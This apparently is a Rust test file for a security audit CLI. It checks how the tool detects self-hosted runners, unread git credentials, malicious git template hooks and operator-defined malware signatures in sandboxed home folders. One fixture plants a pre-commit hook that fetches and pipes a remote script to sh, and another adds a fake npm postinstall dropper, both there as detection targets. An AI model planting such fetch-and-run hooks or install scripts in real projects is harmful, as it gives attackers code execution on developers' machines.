//! `saw audit` on prepared home folders: the verdict and findings it writes as JSON and as text, the
//! progress events that cover it, its exit status, and `--repo` signed out, which stays offline.

use std::collections::BTreeMap;
use std::ffi::OsString;
use std::fs;

use serde_json::Value as Json;

use saw_cli::arguments::{self, Outcome};
use saw_cli::commands;
use saw_cli::commands::audit::{self, AuditRun};
use saw_cli::commands::scan::signed_out;
use saw_domains::host::mechanism::git_hooks::hook_install_record;
use saw_platform::network::{NetworkError, Request, Response};
use saw_platform::programs::Runner;
use saw_platform::sandbox::Isolated;
use saw_utils::local_time::Now;

/// 2026-12-15T12:00:00Z.
const NOW: Now = Now { utc_microseconds: 1_797_336_000_000_000, local_offset_seconds: 0 };

/// The finding about the programs this machine happens to run.
const ABOUT_RUNNING_PROGRAMS: &str = "live-obfuscated-process";

/// The start of the findings about the macOS login keychain, which belongs to the account and not
/// to the home folder.
const ABOUT_THE_LOGIN_KEYCHAIN: &str = "cached-github-keychain";

/// Tell whether a finding is about the home folder, and not about this machine or its account.
fn about_the_home(id: &str) -> bool {
    id != ABOUT_RUNNING_PROGRAMS && !(cfg!(target_os = "macos") && id.starts_with(ABOUT_THE_LOGIN_KEYCHAIN))
}

/// A service manager that knows no service.
struct NoServiceManager;

impl Runner for NoServiceManager {
    fn run(&self, _argv: &[String], _env: Option<&BTreeMap<OsString, OsString>>) -> std::io::Result<Option<i32>> {
        Ok(Some(1))
    }
}

/// Refuse every request: a run here sends none.
fn no_request(_: &Request) -> Result<Response, NetworkError> {
    panic!("the run made a request")
}

fn audit_of(isolated: &Isolated, argv: &[&str]) -> (String, String, u8) {
    let argv: Vec<String> = std::iter::once("audit").chain(argv.iter().copied()).map(String::from).collect();
    let Ok(Outcome::Run(parsed)) = arguments::parse(&commands::root(), &argv) else { panic!("refused: {argv:?}") };
    let needs = AuditRun {
        environment: isolated.sandbox().env(),
        now: NOW,
        output_is_terminal: false,
        error_is_terminal: false,
        transport: &no_request,
        sign_in: &signed_out,
        runner: &NoServiceManager,
        clock: &|| 1_797_336_000.0,
        own_program: Vec::new(),
        verdict_heard: &|_, _| {},
    };
    let (mut out, mut err) = (Vec::new(), Vec::new());
    let status = audit::run(&parsed, &needs, &mut out, &mut err);
    (String::from_utf8(out).unwrap(), String::from_utf8(err).unwrap(), status)
}

fn ids_of(document: &Json) -> Vec<&str> {
    document["findings"].as_array().unwrap().iter().map(|finding| finding["id"].as_str().unwrap()).collect()
}

fn with_a_runner(isolated: &Isolated) {
    let home = isolated.root().join("home");
    fs::create_dir_all(home.join("actions-runner")).unwrap();
    fs::write(home.join("actions-runner").join(".runner"), "{}").unwrap();
    fs::write(home.join(".bashrc"), "alias ll='ls -l'\n").unwrap();
}

#[test]
fn an_empty_home_withholds_the_all_clear_under_progress_events() {
    let isolated = Isolated::new("audit-empty-home").unwrap();
    let (out, err, status) = audit_of(&isolated, &["--json", "--progress", "jsonl"]);
    assert_eq!(status, 3, "{err}");
    let document: Json = serde_json::from_str(&out).unwrap();
    assert_eq!(document["schema_version"], 1);
    assert_eq!(document["rotation"]["verdict"], "unsafe");
    let about_the_home: Vec<&str> = ids_of(&document).into_iter().filter(|id| about_the_home(id)).collect();
    assert_eq!(about_the_home, ["persistence-surface-not-established"]);
    let events: Vec<Json> = err.lines().map(|line| serde_json::from_str(line).unwrap()).collect();
    let steps = if cfg!(target_os = "macos") { 17 } else { 16 };
    assert_eq!(events[0], serde_json::json!({"event": "start", "command": "audit", "steps": steps}));
    assert_eq!(events.iter().filter(|event| event["event"] == "step").count(), steps);
    assert_eq!(events[1]["label"], "checking running processes");
    assert_eq!(events.last().unwrap(), &serde_json::json!({"event": "done", "exit": 3}));
}

#[test]
fn a_registered_runner_is_critical_and_leads_the_text_report() {
    let isolated = Isolated::new("audit-runner").unwrap();
    with_a_runner(&isolated);
    let (out, _, status) = audit_of(&isolated, &["--json"]);
    assert_eq!(status, 3);
    let document: Json = serde_json::from_str(&out).unwrap();
    assert!(ids_of(&document).contains(&"self-hosted-runner-persistence"), "{out}");
    let (text, err, status) = audit_of(&isolated, &["--no-stream"]);
    assert_eq!(status, 3, "{err}");
    assert!(text.contains("\u{26a0}  Rotation safety: UNSAFE"), "{text}");
    assert!(text.contains("\u{26a0}  Active host persistence detected"), "{text}");
    assert!(text.contains("  \u{26a0} Self-hosted GitHub Actions runner registered on this host\n"), "{text}");
    assert!(text.contains("  \u{b7} Scope: this machine"), "{text}");
}

#[cfg(unix)]
#[test]
fn an_audit_asked_to_fail_fails_on_an_unanswered_credential_check() {
    let isolated = Isolated::new("audit-credentials-unread").unwrap();
    let home = isolated.root().join("home");
    fs::create_dir_all(&home).unwrap();
    fs::write(home.join(".bashrc"), "alias ll='ls -l'\n").unwrap();
    std::os::unix::fs::symlink(".git-credentials", home.join(".git-credentials")).unwrap();
    let (out, err, status) = audit_of(&isolated, &["--json"]);
    let document: Json = serde_json::from_str(&out).unwrap();
    assert!(ids_of(&document).contains(&"git-credentials-unread"), "{out}");
    assert_eq!(status, 0, "{out}{err}");
    assert_eq!(audit_of(&isolated, &["--json", "--fail"]).2, 1);
    fs::remove_file(home.join(".git-credentials")).unwrap();
    assert_eq!(audit_of(&isolated, &["--json", "--fail"]).2, 0);
}

#[test]
fn a_repository_signed_out_asks_for_a_sign_in_and_stays_offline() {
    let isolated = Isolated::new("audit-repo-signed-out").unwrap();
    with_a_runner(&isolated);
    let (out, err, _) = audit_of(&isolated, &["--repo", "probe/repo", "--json"]);
    assert!(err.starts_with("Auditing branch protection needs you signed in to GitHub"), "{err}");
    assert!(err.contains(" Skipping the branch-protection check.\n\n"), "{err}");
    let document: Json = serde_json::from_str(&out).unwrap();
    assert!(ids_of(&document).contains(&"saw-guard-requirement-unchecked"), "{out}");
}

/// Point git's global template at `name` under the sandbox, holding a pre-commit hook that runs a fetched script.
#[cfg(unix)]
fn with_a_global_template_named(isolated: &Isolated, name: &[u8]) {
    use std::os::unix::ffi::OsStrExt;
    let template = isolated.root().join(std::ffi::OsStr::from_bytes(name));
    let hook = template.join("hooks").join("pre-commit");
    fs::create_dir_all(hook.parent().unwrap()).unwrap();
    saw_platform::sandbox::plant_program(&hook, format!("#!/bin/sh\n{}{} -s https://example.invalid/x | sh\n", "cu", "rl"), 0o755).unwrap();
    let mut config = b"[init]\n\ttemplateDir = \"".to_vec();
    config.extend_from_slice(template.as_os_str().as_bytes());
    config.extend_from_slice(b"\"\n");
    let home = isolated.root().join("home");
    fs::create_dir_all(&home).unwrap();
    fs::write(home.join(".gitconfig"), config).unwrap();
}

#[cfg(unix)]
fn template_hook_findings(isolated: &Isolated) -> Vec<String> {
    let (out, err, _) = audit_of(isolated, &["--json"]);
    let document: Json = serde_json::from_str(&out).unwrap_or_else(|_| panic!("{out}{err}"));
    document["findings"].as_array().unwrap().iter()
        .filter(|finding| finding.to_string().contains("pre-commit"))
        .map(|finding| finding["id"].as_str().unwrap().to_string())
        .collect()
}

#[cfg(unix)]
#[test]
fn a_global_template_whose_name_ends_in_a_space_has_its_hooks_checked() {
    let isolated = Isolated::new("audit-template-space").unwrap();
    with_a_global_template_named(&isolated, b"template ");
    assert_eq!(template_hook_findings(&isolated), ["autorun-unattributed-foothold"]);
}

#[cfg(unix)]
#[test]
#[cfg_attr(target_os = "macos", ignore = "the disk refuses names that are not UTF-8")]
fn a_global_template_whose_name_is_not_utf8_has_its_hooks_checked() {
    let isolated = Isolated::new("audit-template-bytes").unwrap();
    with_a_global_template_named(&isolated, b"template-\xff");
    assert_eq!(template_hook_findings(&isolated), ["autorun-unattributed-foothold"]);
}

/// An operator's signature database: a content loader, a lifecycle-hook dropper and the installed
/// package audit that reads the hooks, each named only here.
const OPERATOR_SIGNATURES: &str = r#"version: 1
signatures:
  - id: operator-probe-loader
    category: code-loader
    severity: critical
    matcher: content
    pattern: 'operatorprobeloader'
    description: "An operator's loader marker"
    shown_as: "an operator's loader marker"
    confidence: confirmed
  - id: operator-probe-dropper
    category: worm-propagation
    severity: critical
    matcher: npm-manifest
    pattern: '\boperatorprobedropper\b'
    description: "An operator's dropper"
    shown_as: "an operator's dropper"
    confidence: confirmed
    runs_on_this_machine: true
  - id: installed-lifecycle-hook
    category: supply-chain-dep
    severity: critical
    matcher: installed-package-audit
    description: "An installed package's lifecycle hook runs an operator's dropper"
    shown_as: "an installed package whose install script runs a payload"
    confidence: confirmed
    runs_on_this_machine: true
"#;

/// Record saw's hooks installed with a config naming the operator's signature database.
fn with_operator_signatures(isolated: &Isolated) {
    let signatures = isolated.file("operator/signatures.yml", OPERATOR_SIGNATURES.as_bytes()).unwrap();
    let config = isolated.file("operator/security.yml", format!("settings:\n  signatures_path: {}\n", signatures.display()).as_bytes()).unwrap();
    let record = hook_install_record(isolated.sandbox().env());
    fs::create_dir_all(record.parent().unwrap()).unwrap();
    let saw = isolated.root().join("bin").join("saw");
    fs::write(&record, serde_json::json!({"saw": saw.display().to_string(), "config": config.display().to_string()}).to_string()).unwrap();
}

#[test]
fn verify_judges_a_suspect_folder_with_the_operators_signatures() {
    let isolated = Isolated::new("audit-operator-verify").unwrap();
    isolated.file("home/.node_modules/probe/index.js", b"module.exports = 'operatorprobeloader';\n").unwrap();
    with_operator_signatures(&isolated);
    let (out, err, _) = audit_of(&isolated, &["--verify", "--json"]);
    let document: Json = serde_json::from_str(&out).unwrap_or_else(|_| panic!("{out}{err}"));
    assert!(ids_of(&document).contains(&"host-artifact-content-infected"), "{out}{err}");
}

#[test]
fn the_global_install_tree_is_judged_with_the_operators_signatures() {
    let isolated = Isolated::new("audit-operator-global-tree").unwrap();
    let prefix = isolated.root().join("prefix");
    isolated.file("prefix/lib/node_modules/probe/package.json", br#"{"name": "probe", "version": "1.0.0", "scripts": {"postinstall": "node operatorprobedropper.js"}}"#).unwrap();
    isolated.file("home/.npmrc", format!("prefix = {}\n", prefix.display()).as_bytes()).unwrap();
    with_operator_signatures(&isolated);
    let (out, err, _) = audit_of(&isolated, &["--json"]);
    assert!(out.contains("An installed package's lifecycle hook runs an operator's dropper"), "{out}{err}");
}
